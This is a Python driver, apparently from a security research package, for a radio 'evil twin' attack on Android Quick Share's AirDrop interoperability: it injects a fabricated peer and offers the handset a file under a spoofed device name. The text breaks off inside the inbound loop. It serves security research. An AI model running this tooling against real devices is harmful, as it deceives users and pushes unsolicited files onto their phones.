#!/usr/bin/env python3
"""run.py. The driver for the monitor-mode radio route: one command that brings
the radios up, tests whether the handset can reach the attacker over the AWDL
data path, and then runs whichever half of the attack that answer allows.

Part of the artefact package for the monitor-mode radio route against
com.google.android.mosey (Quick Share AirDrop interoperability). This route was
built and then judged not worth completing, and nothing in this component
produced a number in the paper. Read 11_radio_tooling/README.md first.

Method:
    The attack is scored on a thirteen-rung ladder, and the highest rung
    reached is recorded on every run including a failed one, because the
    earliest rejecting check is itself the result when the attack stops there.

        1  injection radiates            8  TLS completes
        2  both real devices audible     9  /Discover accepted
        3  template pinned, has records 10  the attacker's name on screen
        4  fabricated peer on air       11  /Ask received, user chose to send
        5  handset accepts us as a peer 12  /Upload begins
        6  our address is reachable     13  file on disk
        7  TCP reaches our socket

    Rung 6 is the gate, and the whole route turns on it. Each mode declares
    which rungs it can even attempt, and a rung outside that set is printed as
    not applicable rather than as a failure, because a mode that never starts
    the injector cannot reach rungs 1 to 5 no matter how well the attack works.
    An earlier version printed them as failures, so a gate-mode failure read as
    "highest rung reached: 0", which looks like a total collapse and is nothing
    of the kind.

    Two distinctions in the scoring matter more than the rest.

    Rung 10 against rung 11. A 200 from /Ask means the handset raised a prompt
    carrying the attacker's chosen name. It does not mean anybody accepted:
    the receiver answers /Ask immediately rather than blocking on the user, and
    creates its consent entry as not accepted. An earlier version marked rung
    11, "user chose to send", on /Ask returning 200. That claims observed
    consent which was never observed, in the one table the paper's claims are
    drawn from, and it errs in the flattering direction. Rung 11 is now only
    ever inferred from a 200 on /Upload, which requires the state machine to
    have reached accepted.

    Rung 0 against a measured failure. Rung 0 means the experiment never
    started, so it says nothing about AWDL or about the application. Reporting
    it as "the data path is the blocker" would be a claim about the protocol
    drawn from a failure of the apparatus.

    The handset's address is re-read from its own interface table inside the
    retry loop rather than once at the start, and the interface is believed
    over the log. Both are corrections to measured faults. In one step of one
    session the handset held three different addresses inside 47 seconds, and
    the code of that day read the address once and then made three attempts
    against that snapshot, so attempts two and three dialled an address the
    handset had already dropped; dialling a dead address three times is not a
    retry. Separately, at one point the log gave one address while the
    interface held another, so every earlier run had been dialling an address
    taken from the log and a timeout could not be attributed to the data path
    at all.

SAFETY
    This tool drives tools that transmit on a licensed band, and in inbound and
    full mode it puts a consent prompt on the handset's screen under a name the
    operator chooses. Run it only against devices you own or hold written
    authorisation to test, in a room with no third-party Apple device close
    enough to hear the injection.

    The bystander check is not enforced here and is not enforced by
    inject_service.py either. An earlier version of this script printed a claim
    that the injector refused to transmit while strangers were audible, and no
    such check existed; a stated containment control that does not exist is
    worse than having none, so the claim was removed and the absence is printed
    instead. Check the room by hand, or run 03_election/session.py's radio
    check first and read its roll call.

REQUIREMENTS
    Linux, Python 3, standard library only, and root. External binaries: adb,
    iw, ip, tcpdump, and optionally nc, whose absence costs the TCP fallback
    rather than the run. Exactly one handset attached over a debug cable, with
    debugging authorised.

    Files it drives, expected beside this one: 01_bringup.sh and
    inject_service.py, both of which ship here. Two more do not ship in this
    component, because they belong to the components whose results they
    produced: evil_twin.py, needed by --mode full, is in 08_outbound, and
    inbound_ask.py, needed by --mode inbound, is in 06_peer_substitution. Copy
    or link them in before using either mode. Only --mode gate runs from this
    directory as it stands.

    Hardware: tier 4. Two monitor-mode adapters, a handset with Quick Share
    open, and an Apple device with its AirDrop sheet open. There is no offline
    mode.

USAGE
    sudo python3 run.py --mode gate       start here; this decides the rest
    sudo python3 run.py --mode inbound    the half that needs no reachability
    sudo python3 run.py --mode full       the whole route

    sudo python3 run.py --mode gate --data-iface wlan1 --inject-iface wlan2
    sudo python3 run.py --mode gate --announce-first
    sudo python3 run.py --mode inbound --name "NOT-A-REAL-DEVICE-1" \\
        --file payload.jpg --inbound-rounds 3 --discover-first

OUTPUT
    A timestamped directory eviltwin_<mode>_YYYYmmdd_HHMMSS beside the working
    directory, holding transcript.txt with everything printed, capture.pcap,
    logcat.log, owl.log (or owl.log.STALE when the file predates the run),
    owl_full.log taken at the end, inject.log and listener.log where those ran,
    out/ for the injector's own files and loot/ for anything delivered. The
    directory is zipped at the end, and the closing block prints the rung table
    with PASS, not applicable or unreached against every rung, the highest rung
    reached, and what the run established whatever that rung says.
"""
import argparse
import ipaddress
import os
import re
import shutil
import signal
import subprocess
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
BRINGUP = os.path.join(HERE, "01_bringup.sh")
INJECT = os.path.join(HERE, "inject_service.py")
LISTEN = os.path.join(HERE, "evil_twin.py")
INBOUND = os.path.join(HERE, "inbound_ask.py")
OUR_MAC = "02:02:02:02:02:02"
LOG = None

# The rungs. We record the highest one reached, always, including on failure,
# because the earliest rejecting check is itself the result if the attack stops.
RUNGS = [
    (1, "injection radiates"),
    (2, "both real devices audible"),
    (3, "template pinned and carries service records"),
    (4, "fabricated peer on air"),
    (5, "phone accepts us as a peer"),
    (6, "OUR ADDRESS IS REACHABLE   <- the gate"),
    (7, "TCP reaches our socket"),
    (8, "TLS completes"),
    (9, "/Discover accepted"),
    (10, "our name on the victim's screen (sheet or prompt)"),
    (11, "/Ask received, user chose to send"),
    (12, "/Upload begins"),
    (13, "file on disk"),
]
reached = {}
not_applicable = set()
DIALLED = []          # (host, port) actually dialled, in order

# Which rungs each mode can even attempt. In gate mode the injector is never
# started, so rungs 1 to 5 cannot be reached no matter how well the attack
# works. Until 11 August they were nonetheless printed as "not reached", so a
# gate-mode failure always read as "highest rung reached: 0", which looks like
# a total collapse and is nothing of the kind.
# The earlier table was wrong in both directions, and both errors showed up in
# the transcripts of the following day:
#
#   * rung 6 was missing from "inbound", so a gate that WAS tested and DID fail
#     printed as "n/a", i.e. as never attempted. The gate runs in every mode.
#   * rungs 1 and 2 were listed for "inbound", where the injector is never
#     started, so every inbound run printed two unreachable rungs as failures,
#     which is exactly the misreading the n/a column exists to prevent.
#   * "gate" widened to {1,2,3,4,5} under --announce-first, contradicting the
#     comment beside it. Only rung 4 is ever marked on that path.
#   * rung 9 needs /Discover, which run.py only sends with --discover-first.
MODE_SCOPE = {
    "gate":    {6},                        # plus 4 with --announce-first
    "inbound": {6, 7, 8, 10, 11, 12, 13},  # plus 9 with --discover-first
    "full":    set(range(1, 14)),
}


def say(m=""):
    """Print one line and append it to the run transcript, if one is open."""
    print(m, flush=True)
    if LOG:
        with open(LOG, "a", buffering=1) as f:
            f.write(m + "\n")


def rung(n, evidence=""):
    """Record that rung n was reached, with the evidence, and print it."""
    reached[n] = evidence or "reached"
    name = dict(RUNGS)[n]
    say(f"    [RUNG {n:2d}] {name}" + (f"   ({evidence})" if evidence else ""))


def sh(cmd, timeout=60):
    """Run one command and return (return code, stdout and stderr together).

    Never raises: a timeout returns 124 and a missing binary returns 127, both
    with a message in place of the output, so that a failure appears in the
    transcript instead of ending the run.
    """
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return p.returncode, (p.stdout or "") + (p.stderr or "")
    except subprocess.TimeoutExpired:
        return 124, "timed out"
    except FileNotFoundError:
        return 127, f"{cmd[0]} not found"


def eui64(mac):
    """Return the RFC 4291 modified EUI-64 link-local address for one address."""
    m = [int(x, 16) for x in mac.split(":")]
    b = bytes([0xfe, 0x80, 0, 0, 0, 0, 0, 0,
               m[0] ^ 0x02, m[1], m[2], 0xff, 0xfe, m[3], m[4], m[5]])
    return str(ipaddress.IPv6Address(b))


def pixel_awdl_mac():
    """The Pixel's current AWDL address, from its own log. It changes on
    every daemon restart, so never cache it across a toggle."""
    rc, out = sh(["adb", "logcat", "-d"], timeout=40)
    hits = re.findall(r"Starting mosey0 at ([0-9a-f:]{17})", out)
    return hits[-1] if hits else None


def pixel_link_local():
    """The address the phone is holding on mosey0 RIGHT NOW, and how we know.

    Better than deriving it from the last "Starting mosey0 at" line in logcat,
    and 12 August proved it: at 13:59 the log gave fe80::c836:31ff:fe96:21d7
    and the interface was holding fe80::80b3:6bff:fed5:2f02. Every inbound run
    before that change was dialling an address taken from the log, so a timeout
    could not be attributed to the data path at all.

    Skips tentative and deprecated addresses, and keeps the LAST usable one.
    During a rotation the kernel lists the outgoing address first, so taking
    the first match can hand back the very address we are trying to avoid.
    """
    rc, out = sh(["adb", "shell", "ip", "-6", "-o", "addr", "show", "dev",
                  "mosey0", "scope", "link"], timeout=40)
    best = None
    for line in (out or "").splitlines():
        m = re.search(r"inet6\s+([0-9a-f:]+)\/\d+", line, flags=re.I)
        if not m or not m.group(1).lower().startswith("fe80:"):
            continue
        low = line.lower()
        if "tentative" in low or "deprecated" in low:
            continue
        best = m.group(1)
    if best:
        return best, "the phone's mosey0 interface table"
    return None, "no usable link-local IPv6 currently shown on mosey0"


def pixel_dialled_port(since=None):
    """The port the Pixel tried to reach US on, from its own log.

    Note what this is NOT: it is not the port the phone is listening on. Until
    11 August the inbound mode used it as if it were, and it would have aimed
    at 8770, which is the iPad's AirDrop port, not the Pixel's. Use
    pixel_listening_port() for that.
    """
    rc, out = sh(["adb", "logcat", "-d"], timeout=40)
    hits = re.findall(r"fe80::2:2ff:fe02:202[^\n]*?\(port (\d+)\)", out)
    hits += re.findall(r"\[fe80::2:2ff:fe02:202\]:(\d+)", out)
    return hits[-1] if hits else None


def pixel_listening_port():
    """The port the phone is listening on, and how we know. Or (None, why).

    Three sources, best first.

      1. the kernel's own socket table, attributed to Mosey by process name
      2. the phone's own log line "Server is now listening on port: N"
      3. the mDNS record it publishes for _airdrop._tcp, which carries the port

    Source 3 is worth having even though it is the weakest, because it is the
    one an attacker would use: the phone broadcasts it in the clear over the
    link. If 1 and 3 agree, that is worth a sentence in the paper on its own.
    """
    rc, out = sh(["adb", "shell", "su", "-c", "ss -ltnp"], timeout=40)
    for line in (out or "").splitlines():
        if "LISTEN" in line and "mosey" in line:
            m = re.search(r"[:\]](\d+)\s+\S+:\*", line)
            if m:
                return m.group(1), "the kernel socket table: " + line.strip()
    rc, out = sh(["adb", "logcat", "-d"], timeout=40)
    hits = re.findall(r"Server is now listening on port:\s*(\d+)", out or "")
    if hits:
        return hits[-1], "the phone's own log, 'Server is now listening'"
    hits = re.findall(r"_airdrop\._tcp[^\n]*?port:\s*(\d+)", out or "")
    hits = [h for h in hits if h != "0"]
    if hits:
        return hits[-1], "the mDNS record the phone broadcasts in the clear"
    return None, ("nothing is listening. The socket only exists once a peer "
                  "has started a session with the phone: send it one file "
                  "from the iPad first, then run this again.")


def scoped_link_local(host, iface):
    """Append the interface scope to a bare link-local address, if it needs one.

    A link-local address without a scope identifier is ambiguous and the
    connection is made on whichever interface the routing table prefers, which
    is not the AWDL data path.
    """
    if ":" in host and "%" not in host and host.lower().startswith("fe80"):
        return f"{host}%{iface}"
    return host


def say_probe(cmd, timeout=30, max_lines=6):
    """Run one diagnostic command and put its first few lines in the transcript."""
    rc, out = sh(cmd, timeout=timeout)
    say(f"    probe rc={rc}: $ {' '.join(cmd)}")
    lines = [l for l in (out or "").splitlines() if l.strip()]
    if not lines:
        say("      (no output)")
        return rc, out
    for line in lines[:max_lines]:
        say("      " + line)
    if len(lines) > max_lines:
        say(f"      ... ({len(lines) - max_lines} more lines)")
    return rc, out


def neigh_probe(target, iface="awdl0"):
    """Is the phone in our neighbour table? Answer that, and nothing else.

    Deliberately does NOT print the table. On awdl0 it lists every Apple device
    in radio range, which is other people's equipment. Their addresses are
    third-party personal data, they would be written into transcript.txt and
    shipped in the zip, and scrub_personal_data.py cleans frames.csv files, not
    transcripts. Printing only the target also removes the six-line truncation
    that could have hidden the one entry we care about in a busy room.
    """
    bare = str(target).split("%")[0].lower()
    rc, out = sh(["ip", "-6", "neigh", "show", "dev", iface], timeout=20)
    rows = [l.strip() for l in (out or "").splitlines() if l.strip()]
    mine = [l for l in rows if bare in l.lower()]
    say(f"    probe rc={rc}: $ ip -6 neigh show dev {iface}")
    if mine:
        for line in mine:
            say("      " + line)
    else:
        say(f"      the phone ({bare}) is NOT in our neighbour table")
    say(f"      {len(rows) - len(mine)} other entries withheld: bystanders' "
        f"devices, not ours to record")
    return rc, out


def _as_text(v):
    """Return v as text, decoding bytes and turning None into an empty string."""
    if isinstance(v, bytes):
        return v.decode("utf-8", "replace")
    return v or ""


def owl_is_injecting(path="/tmp/owl.log", tail_bytes=400000):
    """Is our own AWDL stack getting frames onto the air, or only trying?

    Returns (verdict, note) where verdict is True, False or None for unknown.

    This is the check the radio route needed and did not have. Across eight
    captures over two days, not one frame carried the attacker's address, while
    the radio log filled with "send MIF" and the runs were written up as though
    the handset had refused the attack. It had never heard it. The radio log
    said why, in a line nobody had read at the time:

        ERROR: unable to inject packet (send: Resource temporarily unavailable)
        ERROR: unable to inject packet (send: Network is down)
        ERROR: unable to inject packet (send: No such device or address)

    640,821 transmit attempts, 639,795 of them refused by the driver. 99.84 per
    cent. Everything above rung 0 was unreachable and nothing we reported about
    AirDrop on those days meant anything.
    """
    try:
        size = os.path.getsize(path)
        with open(path, errors="ignore") as f:
            if size > tail_bytes:
                f.seek(size - tail_bytes)
                f.readline()
            tail = f.read()
    except OSError as exc:
        return None, "owl.log could not be read (%s)" % exc
    fails = tail.count("unable to inject packet")
    sends = tail.count("send MIF") + tail.count("send PSF") + tail.count("Send data")
    if not sends and not fails:
        return None, "owl.log records no transmit attempts at all"
    if fails and fails >= 0.2 * max(1, sends):
        why = ""
        for m in ("Resource temporarily unavailable", "Network is down",
                  "No such device or address", "Operation not permitted"):
            if m in tail:
                why = m
                break
        return False, ("%d of %d recent transmit attempts were REFUSED BY THE "
                       "DRIVER (%s)" % (fails, sends + fails, why or "see owl.log"))
    return True, "%d recent transmit attempts, %d refused" % (sends + fails, fails)


def mark_inbound_rungs(text):
    """Turn inbound_ask.py's output into rungs. Read the /Ask mapping.

    A 200 from /Ask means the phone RAISED a prompt carrying our chosen name.
    It does NOT mean the user accepted: inbound_ask.py's own header records
    that Mosey answers /Ask immediately rather than blocking on the user, and
    creates the consent entry NOT_ACCEPTED. The 12 August version marked rung
    11, "user chose to send", on /Ask -> 200. That claims observed consent that
    was never observed, in the one table the paper draws its claims from, and
    it errs in the direction that flatters us. Corrected: /Ask -> 200 marks
    rung 10, the name on the screen. Consent is only ever inferred from a 200
    on /Upload, which requires the state machine to have reached ACCEPTED.
    """
    if "connected: TLS " in text:
        rung(7, "inbound TCP reached the phone")
        rung(8, "TLS established by inbound_ask.py")
    if "/Discover -> 200" in text:
        rung(9, "/Discover succeeded in inbound mode")
    if "/Ask -> 200" in text:
        rung(10, "accept prompt raised under our chosen name. NOT consent")
    if "/Upload attempt" in text:
        rung(12, "/Upload attempted")
    if "RUNG REACHED: transfer accepted and delivered." in text:
        rung(11, "the user accepted: /Upload returned 200")
        rung(13, "inbound upload accepted by the phone")


def main():
    """Run one session: preflight, recorders, bring-up, the gate, then the mode."""
    global LOG
    ap = argparse.ArgumentParser()
    ap.add_argument("--mode", choices=["gate", "inbound", "full"],
                    default="gate",
                    help="which half of the route to run. gate tests only "
                         "whether the handset can reach the attacker over the "
                         "AWDL data path, which is the question the rest "
                         "depends on, and starts no injector. inbound needs no "
                         "reachability at all: it dials the handset's own "
                         "listener and offers it a file under a chosen name. "
                         "full is the whole route and stops if the gate "
                         "failed. Default gate; start there")
    ap.add_argument("--data-iface", default="wlan1",
                    help="the MediaTek adapter, carries the data path")
    ap.add_argument("--inject-iface", default="wlan2",
                    help="the Alfa, transmits the fabricated peer")
    ap.add_argument("--template-from", default=None,
                    help="MAC to copy service records from. Default: the iPad, "
                         "found automatically")
    ap.add_argument("--name", default="Meeting Room iPad",
                    help="the device name the victim should see")
    ap.add_argument("--file", default=None,
                    help="file to send, inbound mode only")
    ap.add_argument("--duration", type=int, default=120,
                    help="seconds the injector transmits for in full mode, and "
                         "the basis for how long it runs under "
                         "--announce-first. Longer affects every Apple device "
                         "in radio range for longer")
    ap.add_argument("--announce-first", action="store_true",
                    help="put the fabricated peer on air for 30 s BEFORE "
                         "testing the gate. Use this if the gate fails without "
                         "it: the phone may only route to a device it has "
                         "already accepted as a peer.")
    ap.add_argument("--skip-bringup", action="store_true",
                    help="do not run 01_bringup.sh and take the radios as "
                         "already configured. Only when the adapters are known "
                         "to be up, in monitor mode, on the right channel and "
                         "at reduced power, and `owl` is already running: none "
                         "of that is then checked")
    ap.add_argument("--allow-bystanders", action="store_true",
                    help="accepted and recorded, and it changes nothing: no "
                         "bystander check exists in this route, here or in "
                         "inject_service.py, so there is nothing for it to "
                         "override. Check the room by hand instead. It is kept "
                         "so that a command line written against the election "
                         "injector does not fail on an unknown flag")
    ap.add_argument("--port", default=None,
                    help="the phone's AirDrop port, if it has to be given by "
                         "hand. Normally found automatically. This flag used "
                         "to be named in an error message and not exist, so "
                         "the operator was told to do something impossible.")
    ap.add_argument("--i-know-owl-is-deaf", action="store_true",
                    help="run even when our own radio is refusing to transmit. "
                         "Only for diagnosing the radio itself: every result "
                         "above rung 0 will be meaningless.")
    ap.add_argument("--discover-first", action="store_true",
                    help="also send /Discover in inbound mode, which proves "
                         "the endpoint is live before touching the user's "
                         "screen. Rung 9 is only in scope when this is given.")
    ap.add_argument("--inbound-rounds", type=int, default=3,
                    help="how many times to re-read the phone's address and "
                         "dial again. Each round re-reads; this is not the "
                         "same as retrying one address N times.")
    ap.add_argument("--inbound-budget", type=float, default=240.0,
                    help="total seconds to spend on inbound before stopping")
    ap.add_argument("--connect-timeout", type=float, default=8.0,
                    help="seconds for one TLS dial. Short on purpose: the "
                         "phone's address rotates in tens of seconds.")
    ap.add_argument("--inbound-timeout", type=float, default=300.0,
                    help="hard cap on one inbound_ask.py round")
    ap.add_argument("--host", default=None,
                    help="where to reach the phone. Defaults to its AWDL "
                         "address. Give its ordinary Wi-Fi address to test "
                         "whether the wildcard-bound socket is reachable from "
                         "a normal network, which is a claim we have made and "
                         "never once exercised.")
    args = ap.parse_args()

    if os.geteuid() != 0:
        sys.exit("[!] run this with sudo.")

    run_started = time.time()
    stamp = time.strftime("%Y%m%d_%H%M%S")
    run = os.path.join(os.getcwd(), f"eviltwin_{args.mode}_{stamp}")
    os.makedirs(os.path.join(run, "out"), exist_ok=True)
    os.makedirs(os.path.join(run, "loot"), exist_ok=True)
    LOG = os.path.join(run, "transcript.txt")
    pcap = os.path.join(run, "capture.pcap")
    logf = os.path.join(run, "logcat.log")

    say("=" * 72)
    say(f"EVIL TWIN, mode {args.mode}, {stamp}")
    say(f"data {args.data_iface}   inject {args.inject_iface}")
    say("=" * 72)

    # ------------------------------------------------------------- preflight
    bringup_ok, phone_found, pmac, active_mon = None, False, None, "not checked"
    say("\n[1] preflight")
    for t in ("adb", "iw", "ip", "tcpdump"):
        if not shutil.which(t):
            sys.exit(f"[!] {t} missing from PATH.")
    rc, out = sh(["adb", "devices"])
    n = len([l for l in out.splitlines()[1:] if l.strip().endswith("device")])
    say(f"    adb devices attached: {n}")
    if n != 1:
        sys.exit("[!] need exactly one phone over adb.")

    # Whether the data adapter accepts active monitor mode. Record it and never
    # abort on it: the architecture suggests it may not matter, and the answer
    # was guessed at rather than recorded for most of the radio work.
    rc, out = sh(["iw", "dev", args.data_iface, "set", "monitor", "active"])
    active_mon = "SUPPORTED" if rc == 0 else ("NOT supported ("
                                              + out.strip()[:60] + ")")
    say(f"    active monitor on {args.data_iface}: {active_mon}")
    say("    note: recorded, not fatal. The Pixel transmits by userspace "
        "injection and does not wait for hardware acknowledgement.")

    # ------------------------------------------------------------ recorders
    say("\n[2] recorders")
    # Do NOT clear the phone's log. The very next thing this script does is
    # read "Starting mosey0 at" out of it, and on 11 August it cleared the
    # buffer first and then reported that the address could not be found,
    # which sent the operator off to toggle Quick Share for no reason.
    mosey_now = pixel_awdl_mac()
    tcpd = subprocess.Popen(
        ["tcpdump", "-i", args.inject_iface, "-w", pcap, "-s", "0", "-U"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    lf = open(logf, "w", buffering=1)
    lcat = subprocess.Popen(["adb", "logcat", "-v", "epoch,threadtime"],
                            stdout=lf, stderr=subprocess.STDOUT)
    time.sleep(3)
    say(f"    capture -> capture.pcap")
    say(f"    logcat  -> logcat.log")

    children = []

    def cleanup():
        """Stop every child and recorder, then take the radio log and judge it.

        The radio log is copied again here, at the end, because the copy taken
        during bring-up is four seconds long and stops before anything
        interesting happens. Whether the adapter stayed on the air is then
        printed, because a run in which it did not is untested above rung 0 and
        must not be read as a refusal by the handset.
        """
        for p in children:
            try:
                p.send_signal(signal.SIGINT); p.wait(timeout=5)
            except Exception:
                try: p.kill()
                except Exception: pass
        for p in (tcpd, lcat):
            try:
                p.send_signal(signal.SIGINT); p.wait(timeout=5)
            except Exception:
                try: p.kill()
                except Exception: pass
        # The radio log copied during bring-up is four seconds long and ends
        # before anything interesting happens. Take it again now, at the end,
        # and say what it shows. This is the record the earlier runs lacked.
        try:
            shutil.copyfile("/tmp/owl.log",
                            os.path.join(run, "owl_full.log"))
            v, why = owl_is_injecting()
            say("")
            if v is False:
                say("    [!] OUR RADIO WAS REFUSING TO TRANSMIT DURING THIS RUN")
                say(f"        {why}")
                say("        Everything above rung 0 is therefore untested, and")
                say("        no conclusion about AirDrop may be drawn from it.")
            elif v:
                say(f"    our radio stayed on air throughout: {why}")
            else:
                say(f"    could not tell whether our radio stayed on air: {why}")
        except OSError as exc:
            say(f"    could not copy the full owl log ({exc})")
        try: lf.close()
        except Exception: pass

    try:
        # -------------------------------------------------------- bring-up
        if not args.skip_bringup:
            say("\n[3] radio bring-up")
            rc, out = sh(["bash", BRINGUP, args.data_iface, args.inject_iface,
                          OUR_MAC, "44", "BE"], timeout=180)
            for l in out.strip().splitlines():
                say("    " + l)
            bringup_ok = (rc == 0)
            # owl's own log is the only record of what our AWDL stack did, and
            # not one run directory in the whole corpus contains it. Four gate
            # runs on 11 August transmitted nothing at all and there is no
            # evidence anywhere of why.
            # Copy it, but never file a previous run's owl.log as this run's
            # evidence. On 12 August at 11:56 the bring-up failed with "Cannot
            # find device wlan2", owl never started, and a 63.7 MB owl.log from
            # an earlier session was copied in and zipped as if it described
            # that run. The working runs that day produced about 6.5 KB.
            try:
                st = os.stat("/tmp/owl.log")
                fresh = st.st_mtime >= run_started - 5
                shutil.copyfile("/tmp/owl.log",
                                os.path.join(run,
                                             "owl.log" if fresh
                                             else "owl.log.STALE"))
                if fresh:
                    say("    owl.log copied into the run directory")
                else:
                    say(f"    /tmp/owl.log was last written "
                        f"{(run_started - st.st_mtime) / 60.0:.0f} min before "
                        f"this run began, so it belongs to an earlier session. "
                        f"Copied as owl.log.STALE so it cannot be mistaken for "
                        f"evidence about this one.")
            except OSError as exc:
                say(f"    could not copy /tmp/owl.log ({exc}). That file is "
                    f"the only record of what our own radio did.")
            inj_ok, inj_why = owl_is_injecting()
            if inj_ok is False:
                say("")
                say("=" * 68)
                say("    [!] OUR OWN RADIO IS NOT GETTING FRAMES ONTO THE AIR")
                say("=" * 68)
                say(f"    {inj_why}")
                say("")
                say("    Nothing above rung 0 can work while this is true, and")
                say("    every result would say 'the phone refused us' when the")
                say("    phone never heard us. Eight captures over 11 and")
                say("    12 August contain not one frame from our address.")
                say("")
                say("    Try, in this order:")
                say("      1. swap the two adapters over: the one that")
                say("         transmitted successfully on 10 August is the")
                say("         MediaTek, and it is currently the sniffer")
                say("      2. a different USB port for the data adapter")
                say("      3. check the data card's driver, which no transcript")
                say("         this week has recorded:  ethtool -i <data iface>")
                say("")
                if not args.i_know_owl_is_deaf:
                    say("    Stopping. Pass --i-know-owl-is-deaf to run anyway.")
                    return
            elif inj_ok:
                say(f"    our radio is on air: {inj_why}")
            else:
                say(f"    cannot tell whether our radio is on air: {inj_why}")
            if rc != 0:
                say(f"\n[!] bring-up failed (rc={rc}). Everything above is in "
                    f"the transcript, which is kept in the run directory.")
                return
        else:
            say("\n[3] bring-up skipped by request")
            bringup_ok = None

        # ------------------------------------------------ the phone's address
        say("\n[4] the phone")
        pmac = pixel_awdl_mac()
        if not pmac:
            say("    no AWDL address in the log. Toggle Quick Share off and "
                "on, then waiting 60s.")
            for _ in range(30):
                time.sleep(2)
                pmac = pixel_awdl_mac()
                if pmac:
                    break
        if not pmac:
            say("[!] could not find the Pixel's AWDL address. Is Quick Share "
                "on and on screen?")
            return
        pv6 = eui64(pmac)
        phone_found = True
        say(f"    Pixel AWDL MAC : {pmac}")
        say(f"    Pixel address  : {pv6}")
        say(f"    our address    : {eui64(OUR_MAC)}")

        # ------------------------------------------------- optional: announce
        # The gate asks whether the phone will talk to us. Until 11 August it
        # asked that question while we had never told the phone we exist: gate
        # mode does not start the injector, so owl was the only thing on air
        # for us. If Mosey will only route to a device it has admitted as a
        # peer through service discovery, the gate could never pass on its own,
        # and the failure would look like a data-path problem when it is only
        # an ordering problem.
        #
        # --announce-first puts the fabricated peer on air for 30 seconds and
        # leaves it running, then asks the same question. If the gate passes
        # this way and not the other, that difference is itself the finding:
        # reachability is conditional on being an accepted peer.
        inj = None
        if args.announce_first:
            say("\n[4b] announcing ourselves before testing the gate")
            cmd = [sys.executable, INJECT, "--iface", args.inject_iface,
                   "--our-mac", OUR_MAC, "--duration",
                   str(args.duration + 120),
                   "--outdir", os.path.join(run, "out")]
            if args.template_from:
                cmd += ["--template-from", args.template_from]
            # inject_service.py does not define --allow-bystanders, and
            # passing it makes argparse kill the injector instantly. The run
            # then prints "the injector exited early" and the operator has
            # burned a session on a typo of ours.
            say(f"    $ {' '.join(cmd)}")
            inj = subprocess.Popen(cmd,
                                   stdout=open(os.path.join(run, "inject.log"),
                                               "w", buffering=1),
                                   stderr=subprocess.STDOUT)
            children.append(inj)
            for i in range(30, 0, -10):
                say(f"    on air, {i}s before the gate is tested")
                time.sleep(10)
            if inj.poll() is not None:
                say("    [!] the injector exited early. See inject.log. The "
                    "gate below is therefore the same test as before.")
            else:
                rung(4, "injector running while the gate was tested")

        # ------------------------------------------------------- THE GATE
        say("\n[5] THE GATE: can the phone reach us on the AirDrop link?")
        say("    This one test decides whether the rest of the week works.")
        rc, out = sh(["adb", "shell", "ping6", "-c", "5", "-W", "2",
                      "-I", "mosey0", eui64(OUR_MAC)], timeout=60)
        for l in out.strip().splitlines()[:8]:
            say("    " + l)
        # "sendmsg: Invalid argument" means the phone's own kernel refused to
        # send: the source address it bound to had already been deleted by a
        # rotation. Those probes never reached the air, so the run measured
        # nothing. Reporting it as "the attacker is unreachable" is a claim
        # about AirDrop drawn from our own timing.
        never_left = out.count("sendmsg: Invalid argument")
        if never_left:
            say(f"    NOTE: {never_left} of the probes were refused by the "
                f"phone's own kernel before reaching the air, because its "
                f"AWDL address changed underneath the test. The gate result "
                f"below is not a measurement of reachability.")
        gate = (" 0% packet loss" in out) or re.search(r"(\d+) received", out) \
            and int(re.search(r"(\d+) received", out).group(1)) > 0

        if gate:
            rung(6, "ping6 replied")
            say("\n    >>> GATE PASSED. The attacker is reachable on the AWDL "
                "data path. Everything above rung 6 is now ordinary TLS.")
        else:
            say("\n    ping6 did not reply. Trying TCP, because ICMPv6 may be "
                "filtered where TCP is not.")
            port = pixel_dialled_port()
            if port and shutil.which("nc"):
                rc, out = sh(["nc", "-6", "-vz", "-w", "3",
                              f"{eui64(OUR_MAC)}%awdl0", port], timeout=20)
                say("    " + out.strip()[:200])
                if rc == 0:
                    gate = True
                    rung(6, f"TCP reachable on port {port}")
            if not gate:
                if never_left >= 3:
                    say("\n    >>> GATE INVALID, not failed. Most of the probes "
                        "never left the phone because its address rotated "
                        "mid-test. Rerun; this says nothing either way.")
                    return
                say("\n    >>> GATE FAILED. The attacker has no reachable "
                    "address on the AWDL link.")
                say("    That is a measured result, not a wasted run. Keep the "
                    "zip and try --mode inbound, which does not need the phone "
                    "to reach us.")

        if args.mode == "gate":
            return

        # ----------------------------------------------------- inbound mode
        if args.mode == "inbound":
            say("\n[6] INBOUND: we connect to the phone and offer it a file "
                "under a name we choose.")
            payload = args.file or os.path.join(run, "payload.txt")
            if not args.file:
                with open(payload, "w") as f:
                    f.write("This file came from a device that does not exist.\n")

            # Why this is a loop, and why the address is re-read INSIDE it.
            #
            # 12 August, 13:59, one inbound step, three different addresses on
            # the phone: fe80::c836:.. at step [4], fe80::80b3:.. by the time we
            # dialled, fe80::3c00:.. forty-seven seconds later. That day's code
            # read the address once and then made three fifteen-second attempts
            # against that single snapshot, so attempts two and three dialled an
            # address the phone had already dropped. Dialling a dead address
            # three times is not a retry, it is forty-seven seconds of nothing.
            #
            # The listening port did NOT move in that window: the same pid held
            # the same socket throughout. So the address is the thing that has
            # to be re-read, and a round has to be short enough to finish inside
            # one rotation. Hence one 8 s dial per round, address re-read first.
            rounds = max(1, args.inbound_rounds)
            budget_ends = time.time() + max(30.0, args.inbound_budget)
            no_door = None
            for attempt in range(1, rounds + 1):
                if time.time() >= budget_ends:
                    say(f"\n    the inbound budget of {args.inbound_budget:.0f} s "
                        f"is spent after {attempt - 1} round(s). Stopping.")
                    break

                port, how = (args.port, "given on the command line") \
                    if args.port else pixel_listening_port()
                if not port:
                    no_door = how
                    break
                ll_now, ll_how = pixel_link_local()
                host = args.host or ll_now or pv6
                read_at = time.time()

                say(f"\n    --- round {attempt} of {rounds} ---")
                say(f"    the phone is listening on port {port}")
                say(f"    found via {how}")
                if args.host:
                    say(f"    reaching it at {host} rather than over AWDL. If this")
                    say("    works, the socket really is reachable from an")
                    say("    ordinary network, which is a stronger claim than the")
                    say("    one we have been making and have never tested.")
                elif ll_now:
                    say(f"    mosey0 is holding {ll_now}, read just now from "
                        f"{ll_how}")
                    if ll_now != pv6:
                        say(f"    note: step [4] derived {pv6} from the log. The "
                            f"log is not the interface, and on 12 August the two "
                            f"disagreed. The interface wins.")
                else:
                    say(f"    {ll_how}; falling back to {pv6} from the log, which "
                        f"may not be an address the phone holds at all")

                if not args.host and attempt == 1:
